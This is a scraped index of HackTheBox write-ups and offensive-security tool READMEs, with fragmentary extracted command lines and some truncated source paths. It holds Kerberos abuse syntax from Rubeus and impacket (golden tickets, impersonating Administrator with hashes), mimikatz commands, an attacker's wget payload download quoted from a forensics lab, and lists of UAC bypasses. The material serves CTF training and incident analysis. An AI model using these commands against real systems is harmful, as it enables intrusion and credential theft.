# Corpus intégral HTB — momenbasel (27/11/2026)

Source : https://github.com/momenbasel/htb-writeups/ — tous les index (challenges, machines, sherlocks, prolabs, fortresses, endgames, ctf-events, cert-prep, 0xdf, ippsec).
**1319 write-ups** récupérés et nettoyés ; corpus brut : `/tmp/opencode/momenbasel-corpus/pages/`. Aucun flag ni secret conservé.

Chaque entrée : source | titre | techniques de l'index | URL | lignes clés extraites (commandes/techniques).

## .NET decompiler
- Source : `EADME.md` — https://github.com/dnSpy/dnSpy
  - `Go to .NET metadata token, method body, #Blob / #Strings / #US heap offset or #GUID heap index`
  - `/dnSpy/dnSpy.git`
  - `Search assemblies for classes, methods, strings, etc`
  - `Go to metadata token or metadata row commands`

## [0xdf.gitlab.io](https://0xdf.gitlab.io/)
- Source : `EADME.md` — https://0xdf.gitlab.io/
- Techniques indexées : 500+ machines - gold standard, exhaustive detail
  - `netexec-bloodhound`
  - `netexec-kerberoast`
  - `netexec-find-delegation`
  - `netexec-dcsync`
  - `sudo-parameter-injection`
  - `bloodhound-python`
  - `bloodhound-ce-docker`
  - `certipy-relay`

## [0xrick.github.io](https://0xrick.github.io/categories/hack-the-box/)
- Source : `EADME.md` — https://0xrick.github.io/categories/hack-the-box/

## [hackingarticles.in](https://www.hackingarticles.in/)
- Source : `EADME.md` — https://www.hackingarticles.in/
- Techniques indexées : 40+ machines - Raj Chandel, classic era (2017-2022)
  - `Overview This article demonstrates how attackers abuse the SeManageVolumePrivilege Windows token right to escalate from a standard user to SYSTEM on a Windows 10 target.`

## [rana-khalil.gitbook.io](https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/)
- Source : `EADME.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/
- Techniques indexées : 26+ machines - OSCP-focused, no Metasploit

## [snowscan.io](https://snowscan.io/)
- Source : `EADME.md` — https://snowscan.io/
- Techniques indexées : 20+ machines - detailed, consistent quality

## [youtube.com/ippsec](https://www.youtube.com/c/ippsec)
- Source : `EADME.md` — https://www.youtube.com/c/ippsec

## AD relationship mapping
- Source : `EADME.md` — https://github.com/SpecterOps/BloodHound
  - `BloodHound is a monolithic web application composed of an embedded React frontend with`
  - `BloodHound leverages graph theory to reveal hidden and often unintended relationships across identity and access management systems. Powered by`
  - `, BloodHound now supports comprehensive analysis beyond Active Directory and Azure environments, enabling users to map complex privilege relationships across`
  - `BloodHound CE is created and maintained by the`
  - `BloodHound Enterprise`
  - `. The original BloodHound was created by`
  - `Running BloodHound Community Edition`
  - `Quickstart Guide for BloodHound Community Edition`

## ADCS exploitation
- Source : `EADME.md` — https://github.com/ly4k/Certipy
  - `Certipy - AD CS Attack & Enumeration Toolkit`
  - `📡 Relay NTLM authentication to AD CS HTTP(S)/RPC endpoints`
  - `📘 Certipy Wiki`
  - `for instructions on how to install Certipy.`
  - `Certipy supports detection and exploitation of AD CS vulnerabilities across the full range of ESC1-ESC17.`

## Binary analysis
- Source : `EADME.md` — https://ghidra-sre.org
  - `git clone https://github.com/NationalSecurityAgency/ghidra.git`
  - `and/or scripts using Java or Python.`
  - `GCC or Clang, and make (Linux/macOS-only)`

## Binary analysis platform
- Source : `EADME.md` — https://binary.ninja
  - `Automate analysis with C++, Python, or Rust`
  - `Automate analysis with C++, Python, and Rust APIs from inside or outside the UI.`

## Binary security checks
- Source : `EADME.md` — https://github.com/slimm609/checksec.sh

## CLI reverse engineering
- Source : `EADME.md` — https://github.com/radareorg/radare2
  - `locally or via a remote gdb/windbg servers. r2's wide architecture support allows`
  - `The recommended way to install radare2 is from Git repository source:`
  - `git clone https://github.com/radareorg/radare2`
  - `Run Yara from r2 or use r2 primitives from Yara`
  - `Radare2: Libre Reversing Framework for Unix Geeks`
  - `r2 is a complete rewrite of radare. It provides a set of libraries, tools and`
  - `focused on forensics. Today, r2 is a full-featured low-level command-line tool`
  - `r2 can edit files on local hard drives, view kernel memory, and debug programs`

## Comprehensive pentesting reference
- Source : `EADME.md` — https://book.hacktricks.wiki/
  - `git clone https://github.com/HackTricks-wiki/hacktricks`
  - `# Run the docker container indicating the path to the hacktricks folder`
  - `Alternatively, if you have Docker Compose you can just run the following from the repo root:`
  - `docker compose up`
  - `docker-compose.yml`
  - `Linux privesc (LHE)`

## CTF exploit framework
- Source : `EADME.md` — https://github.com/Gallopsled/pwntools
  - `sudo apt-get install python3 python3-pip python3-dev git libssl-dev libffi-dev build-essential`
  - `# EXPLOIT CODE GOES HERE`
  - `sudo apt-get update`
  - `python3 -m pip install --upgrade pip`
  - `python3 -m pip install --upgrade pwntools`
  - `However, some of the features (assembling/disassembling foreign architectures) require non-Python dependencies. For more information, see the`

## Data transformation
- Source : `EADME.md` — https://github.com/gchq/CyberChef
  - `git clone https://github.com/gchq/CyberChef.git`
  - `You can run CyberChef with Docker (no toolchain required) or build it from source with Node.js.`
  - `Docker Desktop must be open and running on your machine`
  - `Option 1: Build the Docker Image Yourself`
  - `docker build --tag cyberchef --ulimit nofile=10000`
  - `Run the docker container`
  - `docker run -it -p 8080:8080 cyberchef`
  - `Option 2: Use the pre-built Docker Image`

## Data transformation toolkit
- Source : `EADME.md` — https://gchq.github.io/CyberChef/

## Directory/DNS/vhost brute-forcing
- Source : `EADME.md` — https://github.com/OJ/gobuster
  - `git clone https://github.com/OJ/gobuster.git`
  - `docker pull ghcr.io/oj/gobuster:latest`
  - `Run gobuster in Docker`
  - `docker run --rm -it ghcr.io/oj/gobuster:latest dir -u https://example.com -w /usr/share/wordlists/dirb/common.txt`
  - `Docker Support`
  - `: Available as a Docker container`
  - `🎯 What Can Gobuster Do?`
  - `Install gobuster`

## Disassembler
- Source : `EADME.md` — https://hex-rays.com/ida-free
  - `Local / GDB Server`

## Disk forensics
- Source : `EADME.md` — https://www.autopsy.com

## Easy
- Source : `EADME.md` — https://0xdf.gitlab.io/2024/04/23/htb-sherlock-meerkat.html
- Techniques indexées : Suricata IDS, Credential Stuffing, CVE-2022-25237
  - `4 "ET EXPLOIT Bonitasoft Authorization Bypass and RCE Upload M1 (CVE-2022-25237)"`
  - `12 "ET EXPLOIT Bonitasoft Authorization Bypass M1 (CVE-2022-25237)"`
  - `Which string was appended to the API URL path to bypass the authorization filter by the attacker’s exploit?`
  - `4 "ET EXPLOIT Bonitasoft Successful Default User Login Attempt (Possible Staging for CVE-2022-25237)"`
  - `It’s using CVE-2022-25237 to upload a zip archive that says it’s an API extension, something like`
  - `Upload / execute / delete wget https://pastes.io/raw/bx5gcr0et8`
  - `Which string was appended to the API URL path to bypass the authorization filter by the attacker’s exploit? (No special characters)`
  - `Python 3.11.7 (main, Dec 8 2023, 18:56:58) [GCC 11.4.0] on linux`

## Easy
- Source : `EADME.md` — https://0xdf.gitlab.io/2023/12/04/htb-sherlock-knock-knock.html
- Techniques indexées : PCAP, FTP, Port Knocking, GonnaCry Ransomware
  - `1679335945.618089 error in /opt/zeek/share/zeek/policy/protocols/ssh/geo-data.zeek, line 30: Failed to open GeoIP location database (lookup_location(SSH::lookup_ip))`
  - `**Be aware running C/bin/GonnaCry or Python/GonnaCry/main.py Python/GonnaCry/bin/gonnacry in your computer, it may harm.**`
  - `What’s the AWS AccountID and Password for the developer “Abdullah”?`
  - `What’s the full path of the file which lead to ssh access of the server by attacker?`
  - `What’s the SSH password which attacker used to access the server and get full access?`
  - `conn.log ftp.log packet_filter.log ssh.log`
  - `Capture.pcap dns.log files.log kerberos.log loaded_scripts.log packet_filter.log smtp.log ssh.log telemetry.log x509.log`
  - `The attacker pings and tries to contact the server on 80 and 443. This is how Nmap does a connection test. 80 and 443 aren’t open, but the ping reply is successful, so then`

## Easy
- Source : `EADME.md` — https://0xdf.gitlab.io/2024/05/22/htb-sherlock-bumblebee.html
- Techniques indexées : phpBB SQLite, Access Log Analysis
  - `Your session token has timed out in order to proceed you must login again.`
  - `Looking at the raw HTML, at the top there’s JavaScript that waits for the page to load and then captures the user’s cookie:`
  - `If there is no cookie, it shows the`

## Easy
- Source : `EADME.md` — https://0xdf.gitlab.io/2024/06/13/htb-sherlock-noted.html
- Techniques indexées : Notepad++ Artifacts, Data Extortion
  - `What is the full path of the script used by Simon for AWS operations?`
  - `The files here seem to be legit files worked on by Simon.Stark. The one having to do with AWS operations is`

## Easy
- Source : `EADME.md` — https://0xdf.gitlab.io/2024/04/09/htb-sherlock-brutus.html
- Techniques indexées : SSH Brute Force, auth.log Analysis
  - `Mar 6 06:37:57 ip-172-31-35-28 sudo: pam_unix(sudo:session): session opened for user root(uid=0) by cyberjunkie(uid=1002)`
  - `Mar 6 06:37:57 ip-172-31-35-28 sudo: pam_unix(sudo:session): session closed for user root`
  - `Mar 6 06:39:38 ip-172-31-35-28 sudo: pam_unix(sudo:session): session opened for user root(uid=0) by cyberjunkie(uid=1002)`
  - `Mar 6 06:39:39 ip-172-31-35-28 sudo: pam_unix(sudo:session): session closed for user root`
  - `Attack involves SSH brute force.`
  - `Investigation will cover from initial access through privesc.`
  - `SSH login sessions are tracked and assigned a session number upon login. What is the session number assigned to the attacker’s session for the user account from Question 2?`
  - `How long did the attacker’s first SSH session last based on the previously confirmed authentication time and session ending within the auth.log? (seconds)`

## Fast port scanner
- Source : `EADME.md` — https://github.com/RustScan/RustScan
  - `. Run scripts through our scripting engine (Python, Lua, Shell supported).`
  - `Full scripting engine support. Automatically pipe results into Nmap, or use our scripts (or write your own) to do whatever you want.`
  - `Automatically pipes ports into Nmap.`
  - `Docker Usage`
  - `RustScan piping results into the custom Python script`
  - `RustScan has a new scripting engine that allows anyone to write scripts in most languages. Python, Lua, and Shell are all supported.`
  - `Want to take your found ports and pipe them into Nmap for further analysis? That's possible. Want to run`

## Fast web fuzzer
- Source : `EADME.md` — https://github.com/ffuf/ffuf
  - `git clone https://github.com/ffuf/ffuf ; cd ffuf ; go get ; go build`
  - `winget install ffuf.ffuf`
  - `go install github.com/ffuf/ffuf/v2@latest`
  - `You can also practise your ffuf scans against a live host with different lessons and use cases either locally by using the docker container`
  - `ffuf --input-cmd 'radamsa --seed $FFUF_NUM example1.txt example2.txt' -H "Content-Type: application/json" -X POST -u https://ffuf.io.fi/FUZZ -mc all -fc 400`
  - `# Now we can just read the payload data in a loop from file for ffuf`
  - `ffuf --input-cmd 'cat $FFUF_NUM.txt' -H "Content-Type: application/json" -X POST -u https://ffuf.io.fi/ -mc all -fc 400`
  - `-b Cookie data `"NAME1=VALUE1; NAME2=VALUE2"` for copy as curl functionality.`

## Flowcharts
- Source : `EADME.md` — https://momenbasel.github.io/htb-writeups/attack-paths/
  - `F["Hashcat Crack Admin Hash"]:::privesc`
  - `H["DCSync Attack: Administrator NTLM Hash"]:::privesc`
  - `H["Kerberoast: mrlky TGS Hash"]:::privesc`
  - `C["CVE-2007-2447: username map script RCE"]:::access`
  - `E["Kerberoasting: Administrator TGS Hash"]:::privesc`
  - `F["sudo -l: perl Has NOPASSWD"]:::privesc`
  - `B["Nmap Script: Heartbleed CVE-2014-0160"]:::recon`
  - `D["Base64 SSH Key Extracted from Memory"]:::access`

## GDB enhanced features
- Source : `EADME.md` — https://github.com/hugsy/gef
  - `features to GDB using the Python API to assist during the process of dynamic analysis and exploit`
  - `assist exploit developers and reverse-engineers when using old school GDB. It provides additional`
  - `d more comprehensible layout to GDB Python API.`
  - `GDB obscurity, avoiding repeating traditional commands, or bringing out the relevant information`
  - `GDB 10.0 or higher`
  - `compiled with Python3.10+`
  - `# using curl`
  - `curl -fsSL https://gef.blah.cat/sh`

## Hard
- Source : `EADME.md` — https://github.com/dbissell6/DFIR/blob/main/WalkThroughs/OpTinselTrace-1-5.md
  - `Use impacket to get hashes.`
  - `Crack with hashcat.`
  - `Please confirm the username of the compromised AWS account?`
  - `arn:aws:s3:::papa-noel`
  - `Edit: I built a tool to visualize aws cloud logs`
  - `Using Volatility and malfind`
  - `Which CVE did the Threat Actor (TA) initially exploit to gain access to DC01?`
  - `CVE-2020-1472`

## Hard
- Source : `EADME.md` — https://github.com/jon-brandy/hackthebox/blob/main/Categories/Sherlocks/APTNightmare/README.md
  - `to decode encoded powershell command (formula used --> from base64 and gunzip). Afterwards using formula (from base64 and xor 35 decimal with null preserving).`
  - `Interesing! It is a python script file. Decoding the base64 text shall give us the persistence command used by the threat actor inside the forged debian package.`
  - `sudo python2 /opt/volatility/vol.py -f Memory_WebServer.mem --profile=LinuxUbuntu_5_3_0-70-generic_profilex64 linux_bash`
  - `Beacon is the name for Cobalt Strike default payload used to create a connection to the victim's machine. Searching on the internet, found a python`
  - `Reviewing nmap activities and identified open ports. (using small`
  - `tshark -r traffic.pcapng -Y "ip.src == <IP> && ip.dst == <IP> && tcp.flags.syn == 1 && tcp.flags.ack == 1" -T fields -e tcp.srcport | sort -n | uniq -c`
  - `tshark -r traffic.pcapng -Y "ip.src == <IP> && ip.dst == <IP> && tcp.flags.syn == 1 && tcp.flags.ack == 1" -T fields -e tcp.srcport | sort -n | uniq -c | wc -l`
  - `flag indeed are coming from a nmap scan response.`

## Kerberos abuse
- Source : `EADME.md` — https://github.com/GhostPack/Rubeus
  - `Rubeus.exe golden </des:HASH | /rc4:HASH | /aes128:HASH | /aes256:HASH> </user:USERNAME> /ldap [/printcmd] [outfile:FILENAME] [/ptt]`
  - `Rubeus.exe kerberoast </spn:"blah/blah" | /spns:C:\temp\spns.txt> </ticket:BASE64 | /ticket:FILE.KIRBI> [/nowrap]`
  - `Rubeus.exe kerberoast </spn:user@domain.com | /spns:user1@domain.com,user2@domain.com> /enterprise </ticket:BASE64 | /ticket:FILE.KIRBI> [/nowrap]`
  - `Rubeus.exe kerberoast </ticket:BASE64 | /ticket:FILE.KIRBI> /autoenterprise [/ldaps] [/nowrap]`
  - `Rubeus.exe asrep2kirbi /asrep:<BASE64 | FILEPATH> </key:BASE64 | /keyhex:HEXSTRING> [/enctype:DES|RC4|AES128|AES256] [/ptt] [/luid:X] [/nowrap]`
  - `Mimikatz can perform the same base64 .kirbi extraction with the following series of commands:`
  - `mimikatz # standard::base64 /output:true`
  - `Let's compare "over-passing-the-hash" via Mimikatz'`

## libc one-shot gadget
- Source : `EADME.md` — https://github.com/david942j/one_gadget
  - `When solving CTF pwn challenges we usually want a one-gadget RCE: a single address in`
  - `-s, --script exploit-script Run exploit script with all possible gadgets.`
  - `r2 == NULL || (s32)[r2+0x4] <= 0x0`
  - `This gem finds them for you, so you don't have to dig through objdump or IDA Pro every`
  - `The script will be run as 'exploit-script $offset'.`
  - `0x38f6c posix_spawn(r0, "/bin/sh", r2, r8, [sp], r3)`
  - `Pass your exploit script to`
  - `To Python Lovers`

## Linux privesc enumeration
- Source : `EADME.md` — https://github.com/peass-ng/PEASS-ng
  - `Linux Privesc official course to master LinPEAS`
  - `to learn tens of linux privesc techniques and master LinPEAS`
  - `that you could exploit and print them to you`

## Medium
- Source : `EADME.md` — https://0xdf.gitlab.io/2024/04/18/htb-sherlock-subatomic.html
- Techniques indexées : Electron Malware, Discord Hijacking
  - `Python package has a way to do this, and it’s on the examples page (this is in a Python console, but could also just write a script):`
  - `Python - Specific modules,`
  - `The easiest way to see this kind of data is though VirusTotal (see [next section]), but it can also be done with Python. The`
  - `Algorithm Hash Path`
  - `The import hash (or ImpHash) was first`
  - `over ten years ago in January 2014. The idea is to hash the PE import table, and that that provides a fingerprint for files developed from the same codebase.`
  - `Calculating this can be done easily with Python:`
  - `The first 1375 lines are defining different strings in different languages:`

## Medium
- Source : `EADME.md` — https://0xdf.gitlab.io/2024/09/04/htb-sherlock-noxious.html
- Techniques indexées : LLMNR Poisoning, Rogue Device Detection
  - `hashcat john.deacon.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `Now we need to confirm whether the attacker captured the user’s hash and it is crackable!! What is the username whose hash was captured?`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `I’ll notice there’s LLMNR as expected, as well as SMB, HTTP, SSH, Kerberos, RPC, and ARP.`
  - `Then it falls back to NTLM auth, where it tries to authenticate as john.deacon (Task 3) in the FORELA domain. This is all happening at 11:18:30 (Task 4)`
  - `from 801 labs gives a nice recap on how to build a hash that can be used with`
  - `username - already have john.deacon`
  - `All of this comes together to make the “hash”:`

## Medium
- Source : `EADME.md` — https://blog.cyberethical.me/htb-sherlock-miscloud
- Techniques indexées : GCP Breach, Gitea Vulnerability
  - `ip.src == <IP> && ssh && ssh.protocol == "SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.3"`
  - `key for SSH purposes and continues from the SSH (revshell traffic gets quieter).`
  - `Algorithm Hash Path`
  - `Pretty nice description from our buddy John here 👍. Here is the initial map of the servers I've created.`
  - `We have some heavy TCP traffic, including TLS and SSH. Possible sensitive data exfiltration.`
  - `John’s credentials to the Gitea service.`
  - `It seems like a threat actor uses some kind of vulnerability in Git or Gitea to expose the files on the server (like`
  - `Another packet looks like an RCE.`

## Medium
- Source : `EADME.md` — https://www.cyberwiredtraining.net/writeups/htb-sherlock-crownjewel-1-jezdr
- Techniques indexées : NTDS.dit Dump, Volume Shadow Copy Service
  - `git clone https://github.com/SigmaHQ/sigma`
  - `. We can take the CallerProcessID which is in Hexadecimal and use Python to turn that into the numerical presentation we’d prefer.`

## Medium
- Source : `EADME.md` — https://0xdf.gitlab.io/2024/05/30/htb-sherlock-nubilum-1.html
- Techniques indexées : AWS CloudTrail, PoshC2, Cloud Forensics
  - `sudo python3 -m pipenv run python3 -u start.py --server`
  - `: Where do you usually access either the AWS managemet console or AWS APIs from?`
  - `Incident Responder`
  - `Docker ip-172-31-24-20-20230130-1628-console-error-log.txt Logs Misc Persistence Podman Process_and_Network System_Info User_Files Virsh`
  - `This is how AWS does logging. There are a bunch of different CloutTrail`
  - `, and other tools. To process the CloudTrail logs, I’m going to spin up an instance of Splunk. I’ll show how to make a Splunk Docker container and populate it with this data in`
  - `AWS Account Compromise`
  - `is a (broken) Python script.`

## Memory forensics
- Source : `EADME.md` — https://github.com/volatilityfoundation/volatility3
  - `Volatility 3 requires Python 3.8.0 or later and is published on the`
  - `git clone https://github.com/volatilityfoundation/volatility3.git`
  - `The version of Python used to run Volatility`
  - `Volatility 3: The volatile memory extraction framework`
  - `Volatility is the world's most widely used framework for extracting digital`
  - `In 2019, the Volatility Foundation released a complete rewrite of the`
  - `framework, Volatility 3. The project was intended to address many of the`
  - `of the rewrite is that Volatility 3 could be released under a custom`

## Modern web proxy
- Source : `EADME.md` — https://caido.io

## Network capture analysis
- Source : `EADME.md` — https://www.wireshark.org

## Network execution toolkit
- Source : `EADME.md` — https://github.com/Pennyw0rth/NetExec
  - `sudo apt install pipx git`
  - `pipx install git+https://github.com/Pennyw0rth/NetExec`
  - `🚩 This is the open source repository of NetExec maintained by a community of passionate people`
  - `NetExec - The Network Execution Tool`
  - `Along with many other contributors, we (NeffIsBack, Marshall-Hallenbeck, and zblurx) developed new features, bug fixes, and helped maintain the original project CrackMapExec.`
  - `repository of the project NetExec (nxc) ! 🎉`
  - `All the hard work and development over the years from everyone in the CrackMapExec project`
  - `Awesome code contributors of NetExec:`

## Network protocol toolkit
- Source : `EADME.md` — https://github.com/fortra/impacket
  - `Impacket is a collection of Python classes for working with network`
  - `python3 -m pipx install impacket`
  - `$ docker build -t "impacket:latest" .`
  - `$ docker run -it --rm "impacket:latest"`
  - `If you believe you have discovered a security vulnerability in Impacket, or if you believe Impacket is being abused or misused, please do`
  - `Impacket was originally created by`
  - `protocols. Impacket is focused on providing low-level`
  - `Getting Impacket`

## Payload repository
- Source : `EADME.md` — https://github.com/swisskyrepo/PayloadsAllTheThings
  - `README.md - vulnerability description and how to exploit it, including several payloads`
  - `Intruder - a set of files to give to Burp Intruder`

## Port scanning & service detection
- Source : `EADME.md` — https://nmap.org
  - `Nmap Network Scanning: The Official Nmap Project Guide to Network Discovery and Security Scanning`
  - `X. In addition to the classic command-line Nmap executable, the Nmap`
  - `Get Nmap 7.993 here`
  - `Nmap.org has been redesigned! Our new mobile-friendly layout is also on`
  - `Nmap 7.90 has been released with Npcap 1.00 along with dozens of other performance improvements, bug fixes, and feature enhancements! [`
  - `Nmap 7.80 was released for DEFCON 27! [`
  - `Nmap turned 20 years old on September 1, 2017! Celebrate by reading`
  - `Nmap 7.50 is now available! [`

## Process monitoring (no root)
- Source : `EADME.md` — https://github.com/DominicBreuker/pspy
  - `Either use Go installed on your system or run the Docker-based build process which ran to create the release.`
  - `For the latter, ensure Docker is installed, and then run`
  - `(Docker needed).`
  - `docker run -it --rm local/pspy-example:latest`
  - `2018/02/18 21:00:03 CMD: UID=0 PID=7 | sudo cron -f`
  - `2018/02/18 21:01:01 CMD: UID=0 PID=22 | python3 /root/scripts/password_reset.py`
  - `This is the result of a Python script used in roots private crontab`
  - `Note that myuser can neither see the crontab nor the Python script.`

## Progression Maps
- Source : `EADME.md` — https://momenbasel.github.io/htb-writeups/skill-trees/
- Techniques indexées : Visual learning paths for AD attacks, web exploitation, Linux/Windows privesc, and cert preparation.
  - `P2 --> UPLOAD[File Upload]:::phase2`
  - `P4 --> BOF[Buffer Overflow]:::phase4`
  - `RECON --> BLOODHOUND[BloodHound]:::basic`
  - `PRIV --> DCSYNC[DCSync]:::advanced`
  - `BloodHound, Impacket, Rubeus, Certify, SharpHound, PowerView. Learn them in order as you progress through the skill levels.`
  - `MISCONFIG --> SUDO[Sudo Abuse]:::basic`
  - `SUDO --> M_SHOCKER2[Shocker - sudo perl]:::machine`
  - `SUDO --> M_NIBBLES2[Nibbles - sudo monitor.sh]:::machine`

## Recursive content discovery
- Source : `EADME.md` — https://github.com/epi052/feroxbuster
  - `sudo apt update && sudo apt install -y feroxbuster`
  - `John-John Tedro`
  - `curl -sL https://raw.githubusercontent.com/epi052/feroxbuster/main/install-nix.sh | bash -s $HOME/.local/bin`
  - `./feroxbuster -u http://127.1 -H Accept:application/json "Authorization: Bearer {token}"`
  - `Proxy traffic through Burp`
  - `Pass auth token via query parameter`
  - `./feroxbuster -u http://127.1 --data-json '{"some": "payload"}'`
  - `./feroxbuster -u http://127.1 --data-json @payload.json`

## Reverse shell generator
- Source : `EADME.md` — https://www.revshells.com/

## ROP chain builder
- Source : `EADME.md` — https://github.com/JonathanSalwan/ROPgadget
  - `$ sudo apt install python3-pip`
  - `$ sudo -H python3 -m pip install ROPgadget`
  - `$ sudo -H python3 -m pip install capstone`
  - `$ sudo -H python3 setup.py install`
  - `$ python3 ROPgadget.py --help`
  - `Or installed into the Python site-packages library, and executed from $PATH.`

## Search & Filter
- Source : `EADME.md` — https://momenbasel.github.io/htb-writeups/finder/
- Techniques indexées : Find machines by difficulty, OS, technique, CVE, or certification. Table and card views with real-time filtering.

## Searchable index of IppSec's HTB videos
- Source : `EADME.md` — https://ippsec.rocks/

## SMB/Samba enumeration
- Source : `EADME.md` — https://github.com/cddmp/enum4linux-ng
  - `apt install smbclient python3-ldap3 python3-yaml python3-impacket`
  - `pacman -S smbclient python-ldap3 python-yaml impacket`
  - `dnf install samba-common-tools samba-client python3-ldap3 python3-pyyaml python3-impacket`
  - `Some examples for specific Linux distributions installations are listed below. Alternatively, distribution-agnostic ways (python pip, python virtual env and Docker) are possible.`
  - `(For Ubuntu 18.04 or below use the Docker or Python virtual environment variant)`
  - `ldapsearch and polenum are natively implemented`
  - `Windows Server 2012 R2`
  - `This demonstrates a run against Windows Server 2012 R2 standard installation. The following command is being used:`

## SQL injection automation
- Source : `EADME.md` — https://github.com/sqlmapproject/sqlmap
  - `git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev`
  - `python sqlmap.py -h`
  - `python sqlmap.py -hh`
  - `Preferably, you can download sqlmap by cloning the`
  - `sqlmap works out of the box with`
  - `To get an overview of sqlmap capabilities, a list of supported features, and a description of all options and switches, along with examples, you are advised to consult the`

## Structured attack recipes
- Source : `EADME.md` — https://thehacker.recipes/

## Template-based vuln scanner
- Source : `EADME.md` — https://github.com/projectdiscovery/nuclei
  - `-nrd, -no-redact disable the built-in redaction of credential headers (Authorization, Cookie, Set-Cookie, ...) in output; keys given with -redact are still redacted`
  - `-pro, -payload-random-order iterate payload combinations in a random order instead of sequentially`
  - `-itoken, -interactsh-token string authentication token for self-hosted interactsh server`
  - `-dtst, -dast-server-token string dast server token (optional)`
  - `-pc, -payload-concurrency int max payload concurrency for each template (default 25)`
  - `-ss, -scan-strategy value strategy to use while scanning(auto/host-spray/template-spray) (default auto)`
  - `-cup, -cloud-upload upload scan results to pdcp dashboard [DEPRECATED use -dashboard]`
  - `-pdu, -dashboard-upload string upload / view nuclei results file (jsonl) in projectdiscovery cloud (pdcp) UI dashboard`

## The most insightful stories about Hackthebox - Medium
- Source : `EADME.md` — https://medium.com/tag/hackthebox

## Tunneling/pivoting
- Source : `EADME.md` — https://github.com/nicocha30/ligolo-ng
  - `How is this different from Ligolo/Chisel/Meterpreter... ?`
  - `Ligolo-ng : Tunneling like a VPN`
  - `📑 Ligolo-ng Documentation (Setup/Quickstart)`
  - `Ligolo-ng 0.8 added a lot of new features, including:`
  - `, to run Ligolo-ng as a service`
  - `(No more SOCKS/Proxychains!)`
  - `Ligolo-ng-demo.webm`
  - `You will find the documentation for Ligolo-ng, as well as the steps to follow to get it up and running on the`

## Unix binary exploitation
- Source : `EADME.md` — https://gtfobins.github.io
  - `GTFOBins is a curated list of Unix-like executables that can be used to bypass local security restrictions in misconfigured systems.`

## Unix binary exploitation reference
- Source : `EADME.md` — https://gtfobins.github.io/
  - `GTFOBins is a curated list of Unix-like executables that can be used to bypass local security restrictions in misconfigured systems.`

## Visual Explorer
- Source : `EADME.md` — https://momenbasel.github.io/htb-writeups/graph/

## Web proxy & scanner
- Source : `EADME.md` — https://portswigger.net/burp

## Windows
- Source : `EADME.md` — https://0xdf.gitlab.io/2026/05/09/htb-overwatch.html
- Techniques indexées : .NET Reversing, WCF Service Injection, DNS
  - `with an injection payload I’ll have RCE.`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-04-24 19:43 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-04-24 19:44 UTC`
  - `uv run /opt/Responder/Responder.py`
  - `Nmap scan report for <IP>`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.37 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Windows event log analysis
- Source : `EADME.md` — https://github.com/WithSecureLabs/chainsaw
  - `git clone https://github.com/WithSecureLabs/chainsaw.git`
  - `git clone https://github.com/sbousseaden/EVTX-ATTACK-SAMPLES.git`
  - `🔍 Search and extract forensic artefacts by string matching, and regex patterns`
  - `git clone https://github.com/SigmaHQ/sigma`
  - `-e, --regex <pattern>... A string or regular expression pattern to search for`
  - `Search all .evtx files for the case-insensitive string "mimikatz"`
  - `./chainsaw search mimikatz -i evtx_attack_samples/`
  - `Search a specific evtx log for logon events, with a matching regex pattern, output in JSON format`

## Windows living-off-the-land
- Source : `EADME.md` — https://lolbas-project.github.io
  - `AWL bypass (ClickOnce, Remote)`
  - `AWL bypass (CMD)`
  - `AWL bypass (INF, Remote)`
  - `UAC bypass (CMD, GUI)`
  - `UAC bypass (GUI, EXE, .NetObjects)`
  - `AWL bypass (DLL (.NET), EXE (.NET))`
  - `UAC bypass (DLL, CMD, GUI)`
  - `AWL bypass (XOML)`

## Windows living-off-the-land binaries
- Source : `EADME.md` — https://lolbas-project.github.io/
  - `AWL bypass (ClickOnce, Remote)`
  - `AWL bypass (CMD)`
  - `AWL bypass (INF, Remote)`
  - `UAC bypass (CMD, GUI)`
  - `UAC bypass (GUI, EXE, .NetObjects)`
  - `AWL bypass (DLL (.NET), EXE (.NET))`
  - `UAC bypass (DLL, CMD, GUI)`
  - `AWL bypass (XOML)`

## Windows privesc PowerShell
- Source : `EADME.md` — https://github.com/PowerShellMafia/PowerSploit
  - `Compresses, Base-64 encodes, and generates command-line output for a PowerShell payload script.`
  - `Invoke-Mimikatz`
  - `Does a simple port scan using regular sockets, based (pretty) loosely on nmap.`

## Windows/AD command reference
- Source : `EADME.md` — https://wadcoms.github.io/
  - `smbclient -L \\<IP> -U test.local/john --pw-nt-hash XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX`
  - `nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='test.local',userdb=usernames.txt <IP>`
  - `python3 getTGT.py test.local/john -dc-ip <IP> -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7`
  - `python3 getST.py -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7 -spn www/server01.test.local -dc-ip <IP> -impersonate Administrator test.local/john`
  - `python3 getST.py -spn www/server01.test.local -dc-ip <IP> -impersonate Administrator test.local/john:password123`
  - `python3 smbclient.py test.local/john:password123@<IP>`
  - `export KRB5CCNAME=/full/path/to/john.ccache; python3 psexec.py test.local/john@<IP> -k -no-pass`
  - `python3 targetedKerberoast.py -d test.local -u john -p password123 --dc-ip <IP>`

## Wordlists for security testing
- Source : `EADME.md` — https://github.com/danielmiessler/SecLists
  - `git clone --depth 1 https://github.com/danielmiessler/SecLists.git`
  - `git clone https://github.com/danielmiessler/SecLists.git`
  - `wget -c https://github.com/danielmiessler/SecLists/archive/master.zip -O SecList.zip && unzip SecList.zip && rm -f SecList.zip`
  - `Git: No commit history (faster)`
  - `Git: Complete`
  - `sudo pacman -S seclists`
  - `: Dictionary of attack patterns and primitives for black-box application fault injection and resource discovery.`
  - `: A list of useful payloads and bypass for Web Application Security and Pentest/CTF`

## 404 — Not found — LazyHackers
- Source : `achines/easy/README.md` — https://lazyhackers.in/posts/certified-htb-writeup-hackthebox
